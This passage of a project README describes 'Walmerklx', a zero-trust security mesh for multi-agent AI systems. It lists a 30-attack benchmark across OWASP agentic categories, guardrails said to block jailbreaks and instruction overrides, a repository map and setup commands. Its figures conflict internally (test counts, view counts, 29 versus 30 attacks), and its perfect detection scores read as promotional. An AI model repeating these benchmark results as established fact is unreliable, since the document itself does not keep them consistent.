  - Pre-compiled binaries tested: [`benign_math.wasm`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/wasm_modules/benign_math.wasm) (addition, Fibonacci), [`data_filter.wasm`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/wasm_modules/data_filter.wasm) (bitmasking), and [`infinite_loop.wasm`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/wasm_modules/infinite_loop.wasm) (runaway timeout verification).

### 4.10 Cryptographic Causal Audit DAG & Merkle Verifier
- Defined in [`dag_logger.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/audit/dag_logger.py) and [`verifier.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/audit/verifier.py).
- Implements a tamper-evident causal graph:
  $$\text{Hash}(v) = \text{SHA3-256}\Big(\text{canonical\_json}(v) \parallel \bigoplus_{p \in \text{parents}} \text{Hash}(p)\Big)$$
- Multi-parent events (e.g., confluent subagent joins) XOR parent hashes deterministically.
- Direct database tampering breaks cryptographic parent links and is immediately flagged by [`DAGVerifier`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/audit/verifier.py).
- Provides Merkle inclusion proofs via `/api/dag/merkle-proof/{node_id}` and SIEM export via [`export_telemetry.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/scripts/export_telemetry.py) (CEF, OpenTelemetry JSON, CSV).

---

## 5. Empirical Security Benchmark (30-Attack Suite)

The security mesh is empirically benchmarked using the 30-attack test suite in [`attacks/attack_definitions.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/attacks/attack_definitions.py), comparing baseline unprotected agent execution (**Scenario A**) against the Walmerklx Zero-Trust Mesh (**Scenario B**).

Results from [`docs/benchmark-report.md`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/docs/benchmark-report.md) and [`experiments/results/comparison.json`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/experiments/results/comparison.json):

| Key Metric | Scenario A (Unprotected) | Scenario B (Walmerklx Mesh) | Defense Efficacy |
|---|:---:|:---:|:---:|
| **Attack Success Rate** | `100.0%` | `0.0%` | **100.0% Attack Elimination** |
| **Attack Detection Rate (TPR / Recall)** | `0.0%` | **`100.0%`** | **Complete Threat Interception** |
| **False Positive Rate (FPR)** | `0.0%` | **`0.0%`** | **0.0% False Positives on Benign Traffic** |
| **Precision / F1-Score** | `N/A` | **`1.000 / 1.000`** | **Optimal Classification** |
| **Quantified Capital Loss Prevented** | `$0.00` | **`$2,480,000.00`** | **Critical Capital Protected** |
| **Mean Execution Latency** | `48.22 ms` | `65.09 ms` | **+16.87 ms Overhead (Under 20ms SLA)** |
| **P95 Execution Latency** | `49.50 ms` | `66.25 ms` | **+16.75 ms Overhead** |

### OWASP Top 10 for Agentic AI (ASI01 - ASI10) Coverage

| OWASP Category | Evaluated Scenarios | Protection Status | Interception Mechanism |
|---|:---:|:---:|:---|
| **ASI01: Agent Goal Hijack** | 5 | **PROTECTED (100%)** | Semantic prompt guardrail, instruction override trap |
| **ASI02: Tool Misuse & Exploitation** | 2 | **PROTECTED (100%)** | MCP argument injection scanner, Wasm memory sandbox |
| **ASI03: Identity & Privilege Abuse** | 2 | **PROTECTED (100%)** | Non-human X.509 PKI, attenuated capability scopes |
| **ASI04: Agentic Supply Chain** | 2 | **PROTECTED (100%)** | SLSA L3 attestation check, dependency CVE audit |
| **ASI05: Unexpected Code Execution (RCE)** | 2 | **PROTECTED (100%)** | Wasmtime sandbox, epoch-interrupted loop termination |
| **ASI06: Memory & Context Poisoning** | 3 | **PROTECTED (100%)** | Session boundary isolation, taint propagation tracking |
| **ASI07: Insecure Inter-Agent Comm** | 3 | **PROTECTED (100%)** | Mutual TLS, SPIFFE SVIDs, signed delegation tokens |
| **ASI08: Cascading Failures** | 3 | **PROTECTED (100%)** | Call graph loop detection, ping-pong circuit breaker |
| **ASI09: Human-Agent Trust Exploitation**| 4 | **PROTECTED (100%)** | Mandatory HITL approval gates across all 8 swarms |
| **ASI10: Rogue Agents** | 3 | **PROTECTED (100%)** | Shadow agent discovery, Zero Ambient Authority enforcement |
| **BENIGN_CONTROL: Operational Baseline** | 1 | **PASS (0.0% FPR)** | Clean pass through all security layers |

---

## 6. Technology Stack & Runtime Dependencies

| Layer | Technologies & Libraries | Purpose & Implementation Details |
|:---|:---|:---|
| **Desktop Application** | Electron v33, React 19, TypeScript, Vite | Dedicated desktop control panel (`SOFTWARES/WalmerklxClient`) featuring 14 interactive operational views (13 feature screens + Standalone Setup Wizard), dual Light & Dark Liquid Glass design system, theme-adaptive Canvas topology, context-isolated IPC, dynamic schema forms, and WebSocket telemetry. |
| **Language & Runtime** | Python 3.13.14 (CPython) | Primary runtime environment (`ADK_Playground/.venv`). Note: Requires Python $\ge$3.11 and <3.14 due to C-extension compatibility. |
| **Agent Framework** | `google-adk` ($\ge$2.0.0a0) | Multi-agent coordination, state contexts, workflow DAG routing, and HITL `RequestInput`. |
| **Agent Communication**| `a2a-sdk` (~0.3.22) | Agent-to-Agent protocol abstractions and inter-swarm RPC transport. |
| **Web & API Framework** | `fastapi` ($\ge$0.110.0), `uvicorn` ($\ge$0.28.0) | High-performance asynchronous REST endpoints, WebSocket streaming, and reverse proxy routing. |
| **Data Validation** | `pydantic` ($\ge$2.0.0) | Strict schema validation for agent inputs, outputs, MCP JSON-RPC messages, and capabilities. |
| **Cryptography & PKI** | `cryptography` ($\ge$42.0.0), `pyspiffe` | X.509 certificate generation, RSA-PSS signatures, SHA3-256 hashing, SPIFFE Workload API client. |
| **Isolated Sandbox** | `wasmtime` ($\ge$18.0.0) | WebAssembly execution engine enforcing 10MB memory limits and thread-safe epoch interruption timeouts. |
| **Policy Engine** | `opa.exe` (Open Policy Agent v0.68+) | Declarative Rego policy evaluation for identity, capability, delegation, and provenance. |
| **LLM Inference** | `google-genai` (Gemini 3.5 Flash Lite), `groq` (GPT-OSS 20B/120B) | Live multi-provider structured LLM completion with automatic markdown stripping and failover. |
| **Data Persistence** | SQLite 3 (WAL Mode) | Persistent storage in `walmerklx_decisions.db` (decisions & trust), `walmerklx_audit.db` (DAG events), and `walmerklx_provenance.db`. |
| **Privacy & DLP** | `presidio-analyzer`, `presidio-anonymizer`, custom regex/entropy engine | Automated PII anonymization and real-time egress secret scrubbing. |
| **Document Export** | `reportlab` ($\ge$4.0.0), `pillow` ($\ge$9.0.0) | Cryptographic PDF summary reports and study plans. |
| **Testing & CI/CD** | `pytest` ($\ge$9.0.0), `pytest-asyncio` | Automated regression testing across swarms, mesh security, and live workflows. |
| **Frontend UI** | HTML5, Vanilla Modern CSS, JavaScript (ES6+) | Dark-mode glassmorphic single-page application with real-time graph visualization and HITL modals. |

---

## 7. Repository Structure & Codebase Map

```
o:\PROJECTS\Walmerklx
├── DELIVERABLES                             # Master compliance, contracts, and architecture documentation
│   ├── Assets/                              # Distribution binaries & installers (Ignored by Git)
│   ├── Documentation/                       # Architecture, contracts, and implementation summaries
│   │   ├── API_CONTRACT.txt                 # Authoritative REST, WebSocket & IPC API contract
│   │   ├── COMPARISON_BASE_PAPER_VS_WALMERKLX.txt # Comparative evaluation against base zero-trust papers
│   │   ├── SYSTEM_ARCHITECTURE.md           # Current-state technical architecture reference
│   │   └── SYSTEM_IMPLEMENTATION_SUMMARY.txt # System implementation and engineering audit summary
│   ├── Research/                            # Academic foundation papers
│   │   └── A_Novel_Zero-Trust_Identity_Framework_for_Agentic_AI.pdf
│   └── README.md                            # Framework master documentation (Current file)
│
├── SOFTWARES                                # Desktop Client Application Layer
│   ├── rules.json                           # Strict desktop UI/UX and data integrity governance rules
│   └── WalmerklxClient                      # Electron + React + TypeScript Desktop Software
│       ├── electron/                        # Electron main process (main.ts) & contextBridge preload (preload.ts)
│       ├── src/                             # React 19 + TypeScript frontend application
│       │   ├── components/                  # Header, Sidebar, DegradationState, ConfirmModal
│       │   ├── views/                       # 10 comprehensive security views (Overview, Registry, Topology, etc.)
│       │   ├── services/                    # apiClient, websocketService, discoveryService, schemaEngine
│       │   ├── types/                       # Authoritative TypeScript interfaces matching API_CONTRACT.txt
│       │   └── index.css                    # Obsidian/Cyan dark cybersecurity design system
│       ├── test/                            # Automated contract test suite (contracts.test.js)
│       ├── package.json                     # NPM dependencies (electron, react, vite, lucide-react)
│       └── README.md                        # Desktop software architecture & operational guide
│
├── pyrefly.toml                             # Pyrefly static type checking configuration
├── pyrefly_errors.json                      # Type-checker error analysis log
├── pyrightconfig.json                       # Pyright root workspace include & extraPaths configuration
│
└── walmerklx_system                         # Core system directory
    ├── .env                                 # Environment credentials & operational configuration flags
    ├── LICENSE                              # Apache 2.0 License with Cybersecurity Addendum
    ├── opa.exe                              # Standalone Open Policy Agent (OPA) binary
    ├── walmerklx_decisions.db               # SQLite database: decisions, Bayesian trust scores, revoked nonces
    │
    ├── ADK_Playground                       # Multi-Agent Application Layer
    │   ├── playground_server.py             # Unified FastAPI server hosting all 8 Swarms (Port 8000/8080)
    │   ├── pyproject.toml                   # Project dependency manifest and Pyright extraPaths
    │   ├── start.ps1                        # Interactive PowerShell control panel to launch swarms & tests
    │   ├── start.bat                        # Batch bootstrap launcher
    │   │
    │   ├── agents                           # The 8 Production Swarms
    │   │   ├── common                       # Shared mesh integration & LLM completion wrapper
    │   │   │   └── walmerklx_wrapper.py     # Live Gemini/Groq gateway, provenance injection & DB logger
    │   │   ├── trifecta_agent/              # 1. Adaptive Study Coach Swarm (10 subagents + PDF export)
    │   │   ├── finance_agent/               # 2. Quantitative Wealth & AML Swarm (10 subagents)
    │   │   ├── medical_agent/               # 3. Emergency Clinical & EHR Swarm (10 subagents)
    │   │   ├── cyber_defense_agent/         # 4. SecOps & MITRE ATT&CK Swarm (10 subagents)
    │   │   ├── devsecops_agent/             # 5. Supply Chain & SLSA L3 Swarm (10 subagents)
    │   │   ├── legal_agent/                 # 6. Regulatory & EU AI Act Swarm (10 subagents)
    │   │   ├── ecommerce_agent/             # 7. Logistics & Margin Elasticity Swarm (10 subagents)
    │   │   └── smart_city_agent/            # 8. Grid & Transit Preemption Swarm (10 subagents)
    │   │
    │   ├── frontend                         # Interactive Web UI
    │   │   └── index.html                   # Pure Vanilla SPA: graph visualizer, HITL modals, trust matrix
    │   ├── mcp_server                       # Model Context Protocol server
    │   │   └── server.py                    # FastMCP tool implementation for document search & PDF ingestion
    │   └── tests                            # Swarm integration test suite
    │       ├── test_all_agents.py           # Pytest suite validating all 8 swarms (15 tests)
    │       └── test_live_workflow.py        # Live multi-agent inference test against Google Gemini
    │
    ├── Mesh                                 # Zero-Trust Sidecar Security Mesh (Port 8002)
    │   ├── requirements.txt                 # Mesh standalone Python requirements
    │   ├── walmerklx_audit.db               # SQLite database: SHA3-256 Causal DAG events
    │   ├── walmerklx_provenance.db          # SQLite database: W3C PROV-O dynamic taint records
    │   │
    │   ├── src                              # Security Mesh Core Implementation
    │   │   ├── main.py                      # Primary FastAPI sidecar mesh application (1,787 lines)
    │   │   ├── audit/                       # Causal DAG logger (dag_logger.py) & verifier (verifier.py)
    │   │   ├── gateway/                     # Token-bucket limiter, circuit breaker, MCP gateway
    │   │   ├── mesh/                        # PKI identity, capability, fast Bloom revocation, shadow discovery
    │   │   ├── opaf/                        # OPA client interface (policy.py)
    │   │   ├── security/                    # DLP secret scanner, prompt guardrails, decision engine, risk model
    │   │   ├── siem/                        # Telemetry collector & Bayesian reputation engine
    │   │   ├── soar/                        # Autonomous SOAR response orchestrator
    │   │   └── wasm_sandbox/                # Wasmtime runtime with epoch-interruption timer
    │   │
    │   ├── circuits                         # Zero-Knowledge Circuit Prototypes
    │   │   └── delegation.circom            # Circom capability delegation verification template
    │   ├── policies                         # Open Policy Agent (Rego) policies & tool registry
    │   │   ├── authorization.rego           # Access control policy
    │   │   ├── capability.rego              # Capability verification policy
    │   │   ├── delegation.rego              # Monotonic delegation attenuation policy
    │   │   ├── identity.rego                # DID identity verification policy
    │   │   ├── provenance.rego              # Provenance taint tracking policy
    │   │   └── tool_registry.json           # Tool DIFC security labels (Biba & Bell-LaPadula)
    │   ├── wasm_modules                     # Compiled WebAssembly binaries (.wasm and .wat)
    │   │   ├── benign_math.wasm             # Safe arithmetic (Add, Fibonacci)
    │   │   ├── data_filter.wasm             # Safe bitmask filtering
    │   │   └── infinite_loop.wasm           # Malicious runaway loop for timeout testing
    │   └── tests                            # Mesh unit & integration tests (42 tests)
    │       ├── test_beast_mesh.py           # Comprehensive perimeter security tests
    │       ├── test_extended_api.py         # REST API endpoint tests
    │       ├── test_identity_capability.py  # Capability issuance, delegation, & revocation
    │       ├── test_stage_7_8.py            # Bayesian trust math & risk model tests
    │       ├── test_stage_9_10.py           # Wasm sandbox lifecycle & SOAR integration
    │       └── test_stage_11_12.py          # Cryptographic DAG logger & tamper detection
    │
    ├── AGENT / walmerklx_client             # Client Interceptor SDK
    │   ├── client.py                        # WalmerklxInterceptor sidecar client with local fallback
    │   └── exceptions.py                    # SecurityViolationError, PolicyDeniedError, etc.
    │
    ├── attacks                              # 30-Attack Adversarial Benchmark Framework
    │   ├── attack_definitions.py            # Definitions for CTL-001 control + ATK-001 through ATK-029
    │   └── attack_runner.py                 # Runner executing attacks against Scenario A vs Scenario B
    │
    ├── certs                                # Workload Cryptography & Non-Human PKI
    │   ├── ca_cert.pem                      # Root CA Public Certificate (4096-bit RSA)
    │   ├── ca_key.pem                       # Root CA Private Key
    │   ├── registry.json                    # Metadata registry of all 92 workload DIDs and cert paths
    │   └── <workload_name>/                 # 91 workload folders with agent_cert.pem, agent_key.pem, did.txt
    │
    ├── experiments                          # Benchmark Execution & Datasets
    │   ├── benchmark.py                     # A/B empirical evaluation engine (computes recall, latency, loss)
    │   ├── run_experiments.py               # Orchestrator for benchmark trials
    │   └── results/                         # Empirical output datasets (JSON & CSV)
    │
    ├── docs                                 # Documentation & Generated Reports
    │   └── benchmark-report.md              # Detailed empirical security benchmark report
    │
    ├── DELIVERABLES                         # Compliance & SIEM Artifacts
    │   ├── evaluation_dataset.json          # Machine-readable benchmark evaluation dataset
    │   └── telemetry_exports/               # Exported SIEM telemetry in CEF, CSV, and OTel JSON formats
    │
    └── scripts                              # Automation & Maintenance Tooling
        ├── verify_system.py                 # Master 35-check system verification & regression suite
        ├── generate_all_agent_certs.py      # Re-generates all 92 workload X.509 certs & DIDs
        ├── simulate_swarm_traffic.py        # Real-time multi-agent concurrent load generator
        ├── export_telemetry.py              # Exports immutable DAG audit events to CEF / OTel / CSV
        ├── build_wasm_modules.py            # Compiles .wat text files into .wasm binaries
        ├── upgrade_decisions_db.py          # Database schema migrations & upgrades
        └── attack_runner.py                 # Comprehensive benchmark runner
```

---

## 8. Getting Started & Operational Runbook

### Prerequisites
- **Operating System**: Windows 10/11, Ubuntu 22.04+, or macOS Sonoma+.
- **Python**: Version **3.11, 3.12, or 3.13** (Do **not** use Python 3.14+ due to pydantic/fastapi compiled extensions).
- **Virtual Environment**: Use the pre-configured virtual environment in [`walmerklx_system/ADK_Playground/.venv`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/ADK_Playground/.venv) or create a fresh Python 3.13 venv.
- **LLM Credentials**: Valid API keys for Google Gemini or Groq (optional when running in `MOCK_LLM=1` test mode).

### Environment Configuration

Configure `walmerklx_system/.env` (or `walmerklx_system/ADK_Playground/.env`):

```bash
# Live LLM API Keys (Leave blank to use built-in deterministic offline mock mode)
GEMINI_API_KEY="your-google-gemini-api-key"
GROQ_API_KEY="your-groq-cloud-api-key"

# Live Model Selection
DEFAULT_LLM_MODEL="gemini-3.5-flash-lite"
GEMINI_MODEL="gemini-3.5-flash-lite"
GROQ_MODEL="openai/gpt-oss-20b"

# Mesh Networking & Gateways
WALMERKLX_MESH_URL="http://127.0.0.1:8002"
PORT=8000
ALLOW_ORIGINS="*"

# Operational Mode Flags
# Set MOCK_LLM=0 to execute real live LLM inference; set to 1 for fast offline testing
MOCK_LLM=0
INTEGRATION_TEST=FALSE
```

### Execution Commands

All commands below should be run from `o:\PROJECTS\Walmerklx\walmerklx_system` using the designated virtual environment Python:

```powershell
# Alias the Python executable (PowerShell)
$PYTHON = "ADK_Playground\.venv\Scripts\python.exe"

# 1. Run the Complete 35-Check System Verification Suite
& $PYTHON scripts/verify_system.py

# 2. Run All 18 Multi-Agent Swarm Tests
& $PYTHON -m pytest ADK_Playground/tests/ -v

# 3. Run All 66 Zero-Trust Mesh Tests (including SPIFFE, ZK Delegation, and Mongo Provenance)
& $PYTHON -m pytest Mesh/tests/ -v

# 4. Launch the Interactive ADK Multi-Agent Playground Web Server (Port 8000)
& $PYTHON ADK_Playground/playground_server.py
# -> Open http://localhost:8000 in your browser to interact with all 8 swarms

# 5. Launch the Zero-Trust Sidecar Security Mesh (Port 8002)
& $PYTHON Mesh/src/main.py

# 6. Execute the 30-Attack Adversarial Penetration Benchmark
& $PYTHON scripts/attack_runner.py --scenario b

# 7. Export Cryptographic DAG Audit Logs to SIEM Formats (CEF, OTel, CSV)
& $PYTHON scripts/export_telemetry.py --format all --verify-integrity

# 8. Launch the Walmerklx Desktop Control Panel (Electron + TypeScript)
cd o:\PROJECTS\Walmerklx\SOFTWARES\WalmerklxClient
npm run desktop
# Or for browser development mode:
# npm run dev
```

### Interactive Control Panel (PowerShell)

For rapid local testing and development, run the interactive launcher menu:

```powershell
cd o:\PROJECTS\Walmerklx\walmerklx_system\ADK_Playground
.\start.ps1
```

The menu provides instant one-click commands to launch individual swarms on dedicated ports (8000-8003), launch the custom playground server on port 8080, run automated pytest suites, or cleanly terminate hanging ports.

---

## 9. Current Implementation Status & Verification Matrix

| Component / Subsystem | Source Location | Implementation Status | Verification Evidence |
|:---|:---|:---:|:---|
| **Walmerklx Desktop Client** | `SOFTWARES/WalmerklxClient` | **VERIFIED** | 14 interactive views (13 feature screens + Standalone Setup Wizard), dual Light & Dark Liquid Glass design system, theme-adaptive Canvas topology, contextBridge typed IPC, automated contracts test suite passing 11/11 (`npm test`), 0 TypeScript/build errors |
| **Root CA & 92 Workload PKI** | `certs/`, `scripts/generate_all_agent_certs.py` | **VERIFIED** | 92 certs, keys, and DIDs valid on disk; X.509 signature verification passes (`verify_system.py`) |
| **Bloom Filter Fast Revocation** | `Mesh/src/mesh/fast_revocation.py` | **VERIFIED** | Sub-microsecond capability revocation verified in `test_beast_mesh.py` |
| **8 Swarms & 80 Subagents** | `ADK_Playground/agents/` | **VERIFIED** | All 80 subagent graph topologies registered and passing in `test_all_agents.py` |
| **Token-Bucket Rate Limiter** | `Mesh/src/gateway/token_limiter.py` | **VERIFIED** | RPM, TPM, budget limits, and >300% surge anomaly detection verified in `test_beast_mesh.py` |
| **Circuit Breaker & Loop Detector** | `Mesh/src/gateway/circuit_breaker.py` | **VERIFIED** | Graph cycle and ping-pong state transitions verified in `test_beast_mesh.py` |
| **MCP Tool Security Gateway** | `Mesh/src/gateway/mcp_gateway.py` | **VERIFIED** | JSON-RPC 2.0 command injection, SSRF, and SQLi blocked in `test_beast_mesh.py` |
| **DLP Scrubber** | `Mesh/src/security/dlp.py` | **VERIFIED** | Regex + Luhn credit card verification and secret redaction passing in `test_beast_mesh.py` |
| **Prompt Injection Guardrails**| `Mesh/src/security/guardrails.py` | **VERIFIED** | Jailbreaks, DAN mode, instruction override, markdown exfiltration blocked in `verify_system.py` |
| **Wasm Isolated Sandbox** | `Mesh/src/wasm_sandbox/runner.py` | **VERIFIED** | Epoch-interrupted infinite loop terminated within 50ms; math and bitmask verified |
| **Causal Audit DAG & Verifier** | `Mesh/src/audit/` | **VERIFIED** | SHA3-256 parent XOR hash verified; tamper-evidence confirmed on direct DB alteration |
| **30-Attack Benchmark Suite** | `attacks/`, `experiments/` | **VERIFIED** | 100% detection rate on 29 attacks, 0.0% false positives on control (`benchmark-report.md`) |
| **Live Multi-Provider LLM Gateway**| `ADK_Playground/agents/common/` | **VERIFIED** | Real generation on Quantum Key Distribution (BB84) & finance optimization via Gemini 3.5 Flash Lite |
| **Interactive Frontend UI** | `ADK_Playground/frontend/index.html`| **VERIFIED** | Single-page UI with subagent visualizer, HITL approval modals, and trust matrix |
| **SPIFFE / SPIRE Workload API**| `Mesh/src/mesh/spiffe_cert_manager.py`| **FULLY INTEGRATED & VERIFIED** | Official `spiffe` library, automated rotation stream subscriber, trust bundle root authority chain verification, SAN URI SPIFFE ID matching, and strict fail-closed production mode (`test_spiffe_security.py` 6/6 passed) |
| **Zero-Knowledge Delegation** | `Mesh/circuits/delegation.circom`, `Mesh/src/mesh/zk_delegation.py` | **FULLY INTEGRATED & VERIFIED** | Poseidon sponge hasher + Fiat-Shamir NIZKPoK on BN254 elliptic curve, identity binding, scope attenuation, temporal bounding, API routes (`test_zk_delegation.py` 9/9 passed, 1.37ms latency) |
| **MongoDB Provenance Adapter** | `Mesh/src/security/provenance.py` | **FULLY INTEGRATED & VERIFIED** | `MongoProvenanceStore` with connection pooling, index optimization, URI credential sanitization, BFS causal graph lineage traversal, and fail-closed backend switching (`test_mongo_provenance.py` 7/7 passed) |
| **SQLite Concurrency & WAL** | `Mesh/src/mesh/db_utils.py` | **HARDENED & VERIFIED** | Unified WAL connection pooling, 30s busy timeout, and backoff retries; verified under multi-threaded load (`test_sqlite_concurrency.py` 2/2 passed) |

---

## 10. Technical Constraint Rectification & Production Audit

### Verified Status of Documented Constraints

1. **Python Version Boundary (`>=3.11, <3.14`)**:
   - **Empirical Validation**: The codebase runs cleanly under Python 3.13.14 (38/38 system verification checks and 65 unit tests pass).
   - **Root Cause Verified**: Python 3.14.6 preview deadlocks during C-extension initialization in PyTorch (`sentence_transformers` model loading). The constraint `requires-python = ">=3.11,<3.14"` in `pyproject.toml` is strictly necessary and empirically verified.
2. **Git Repository & Workspace Integrity**:
   - **Rectified**: Git repository initialized at workspace root (`o:\PROJECTS\Walmerklx`) on branch `theoriongd`.
   - **Hygiene**: Updated `.gitignore` to strictly exclude runtime artifacts (`*.db`, `*.db-shm`, `*.db-wal`, `*.exe`) while preserving strict security boundaries around `.env`, `*.pem`, and `*.key`.
3. **SPIRE Daemon Integration & Policy Enforcement**:
   - **Rectified**: Eliminated silent fallback vulnerability. When `WALMERKLX_PROD=true` or `SPIFFE_ENFORCE=true`, `SpiffeCertManager` and `main.py` fail closed with `RuntimeError` if the SPIRE Workload API is unreachable or returns expired/invalid SVIDs.
   - **Development**: Local development mode (`WALMERKLX_PROD=false`) retains the file-based X.509 CA without weakening production security.
4. **SQLite Concurrency & Transaction Resilience**:
   - **Rectified**: Implemented centralized database utilities in [`db_utils.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/mesh/db_utils.py) providing `managed_connection`, WAL mode (`PRAGMA journal_mode=WAL`), `PRAGMA busy_timeout=30000`, `PRAGMA synchronous=NORMAL`, and exponential backoff with jitter (`execute_with_retry`).
   - **Validation**: Stress-tested with 8 concurrent worker threads writing 200 records simultaneously in [`test_sqlite_concurrency.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/tests/test_sqlite_concurrency.py) with 0 lock errors and 100% database integrity.
5. **Zero-Knowledge Delegation Circuit (`delegation.circom`)**:
   - **Audited & Formalized**: Refactored [`delegation.circom`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/circuits/delegation.circom) to enforce permission subset attenuation (`PermissionAttenuation`), temporal non-escalation, and identity-bound commitment hashing.
   - **Architectural Preservation**: Documented in [`circuits/README.md`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/circuits/README.md) why the production runtime in [`delegation.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/mesh/delegation.py) intentionally utilizes RSA-PSS chained signatures to guarantee the sub-20ms latency SLA (SNARK proving takes 180-750ms).

### Technical Roadmap

- [ ] **Distributed Audit Storage**: Provide an optional CockroachDB / PostgreSQL backend adapter for `walmerklx_decisions.db` and `walmerklx_audit.db`.
- [ ] **Full ZK-SNARK Delegation Verification**: Replace the Circom template with a production Poseidon/Groth16 verifier compiled to WebAssembly.
- [ ] **Native OTel Exporter Daemon**: Implement a persistent background sidecar daemon streaming OpenTelemetry log records directly to Datadog or Grafana Loki.
- [ ] **Dynamic Multi-Host SPIRE Federation**: Automated trust domain federation across Kubernetes clusters for cross-cluster multi-agent mesh communication.

---

## 11. The Need of This Software: Architectural Analysis of WalmerklxClient

An architectural analysis of the Walmerklx desktop presentation and telemetry layer ([`SOFTWARES/WalmerklxClient`](file:///o:/PROJECTS/Walmerklx/SOFTWARES/WalmerklxClient)) demonstrates why a dedicated, context-isolated desktop software is an operational necessity for zero-trust multi-agent governance:

### 11.1 The "Machine-Speed Cascade" Observability Problem
Autonomous multi-agent systems—coordinating 8 swarms and 80 subagents over Model Context Protocol (MCP) JSON-RPC and Agent-to-Agent (A2A) channels—execute tasks at velocities far exceeding human cognitive bandwidth:
- **Runaway Cascades:** In adversarial or bug-induced edge cases, cyclic reflection loops and prompt ping-pong storms (OWASP ASI08) trigger thousands of tool calls within seconds.
- **Low-Latency Telemetry:** Web-based polling and delayed log pipelines fail to capture fast-moving privilege escalations. `WalmerklxClient` connects directly to the sidecar mesh via WebSockets (`ws://127.0.0.1:8002/ws/telemetry`) to stream real-time telemetry, enabling instant inspection and dynamic circuit breaker tripping.

### 11.2 Human-in-the-Loop (HITL) Governance via Liquid Glass Design System
Autonomous agents making high-stakes decisions across quantitative finance, clinical triage, legal contracts, and smart power grids require real-time human verification.
- **Cognitive Clarity & Dual Themes:** Dense cryptographic invariants (X.509 DIDs, Biba/BLP clearance levels, BN254 ZK capability delegation proofs, and Bayesian reputation drifts) are simplified through `WalmerklxClient`'s **Liquid Glass Design System** with complete dual-theme support (Dark & Light modes) and theme-adaptive dynamic Canvas topology rendering.
- **Narrative Waypoints across 14 Operational Views:** Across all 14 interactive views (13 feature screens + Standalone Setup Wizard), sticky glassmorphic HUDs with progress meters, animated radar compass waypoints, quick-jump pills, and expandable Story Map drawers guide operators through structured narrative chapters (e.g., `01 // PERIMETER`, `02 // 16 ENGINES`, `03 // FLIGHT STREAM`), ensuring operators understand policy ramifications before confirming quarantine or execution actions.

### 11.3 Workstation-Level Security Isolation vs. Vulnerable Browsers
Standard web applications running in consumer browsers expose administrative control channels to browser extension spyware, cross-site scripting (XSS), shared local storage leaks, and external cloud telemetry snooping:
- **Electron Multi-Process Sandboxing:** `WalmerklxClient` enforces `contextIsolation: true`, `nodeIntegration: false`, and strictly typed `contextBridge` IPC handlers.
- **Client-Side Cryptographic Enforcement:** The desktop layer pins mTLS client certificates and validates ephemeral DPoP (Demonstrating Proof-of-Possession) token bindings, guaranteeing that root cryptographic material and private keys never leave the operator's air-gapped machine.

### 11.4 Cryptographic Causal DAG Audit & Mathematical Non-Repudiation
Centralized cloud log aggregators can be compromised, modified, or truncated. `WalmerklxClient` embeds direct client-side DAG verification:
- **Local Database Lineage:** Inspects SQLite WAL (`Mesh/walmerklx_audit.db`) and MongoDB Atlas causal event chains with SHA3-256 parent XOR hash linkages.
- **Mathematical Non-Repudiation:** Executes `DAGVerifier.verify_dag()` on-demand, proving mathematically whether log blocks remain `INTACT` or have suffered post-facto tampering.

### 11.5 Dynamic Policy Simulation & 30-Attack Adversarial Cockpit
Security engineers need a safe, isolated environment to evaluate policies before pushing them to live agent swarms:
- **Interactive OPA Rego Sandbox:** Test and validate Open Policy Agent (`authorization.rego`) rules against simulated agent payloads.
- **30-Vector Benchmark Cockpit:** Execute all 30 MITRE ATLAS and OWASP Agentic ASI01-ASI10 attack vectors in a live testbed to observe real-time zero-trust containment with 0% false positives.

### 11.6 Concrete Architectural & Operational Enhancements to `walmerklx_system`
The desktop software [`WalmerklxClient`](file:///o:/PROJECTS/Walmerklx/SOFTWARES/WalmerklxClient) fundamentally enhances and elevates the capabilities of the core [`walmerklx_system`](file:///o:/PROJECTS/Walmerklx/walmerklx_system) backend in six key operational dimensions:

1. **Interactive Multi-Agent Topology & Communication Mesh Visualizer:**
   While `walmerklx_system` computes cryptographic identity graphs and DIFC lattices headlessly, `WalmerklxClient` renders dynamic node-edge relationship graphs in real time. Operators can visually audit inter-agent routing, inspect active SPIFFE/X.509 DID SANs, identify disconnected or quarantined subagents, and trace active communication paths across all 8 production swarms and 80 subagents.
2. **Real-Time Zero-Trust Interception Cockpit with Sub-Second WebSocket Streaming:**
   `walmerklx_system` processes high-throughput A2A messages and MCP tool invocations through 16 defensive engines. `WalmerklxClient` connects directly to the sidecar's real-time WebSocket telemetry channel (`ws://127.0.0.1:8002/ws/telemetry`), providing instant sub-second visual updates for prompt injection blocks, DLP secret redacting, rate-limit trips, and SOAR quarantine triggers without introducing polling overhead.
3. **Safe In-Memory Policy Evaluation & Rego Sandbox:**
   Rather than applying untested OPA Rego policies directly to the runtime mesh, `WalmerklxClient` provides an interactive sandbox allowing security architects to test and validate `authorization.rego` rules against simulated agent payloads and clearance levels, preventing misconfigurations and unauthorized lockouts.
4. **Interactive Causal DAG Provenance & Cryptographic Tamper Verification:**
   The desktop client exposes a visual Merkle DAG explorer that queries `walmerklx_system`'s SQLite WAL (`walmerklx_audit.db`) and MongoDB Atlas stores. Operators can visually inspect parent-child XOR linkages and trigger on-demand `DAGVerifier.verify_dag()` cryptographic audits with instant non-repudiation feedback (`INTACT` / `CORRUPTED`).
5. **Interactive 30-Attack Adversarial Benchmark Testbed:**
   Instead of running static CLI scripts (`experiments/benchmark_30_attacks.py`), `WalmerklxClient` provides an integrated Red-vs-Blue adversarial cockpit where operators can trigger any of the 30 MITRE ATLAS / OWASP ASI01-ASI10 attacks against live agents and observe multi-layered zero-trust containment, Bayesian trust decay, and SOAR self-healing responses in real time.
6. **Hardened Client-Side Cryptographic Pinning & DPoP Token Protection:**
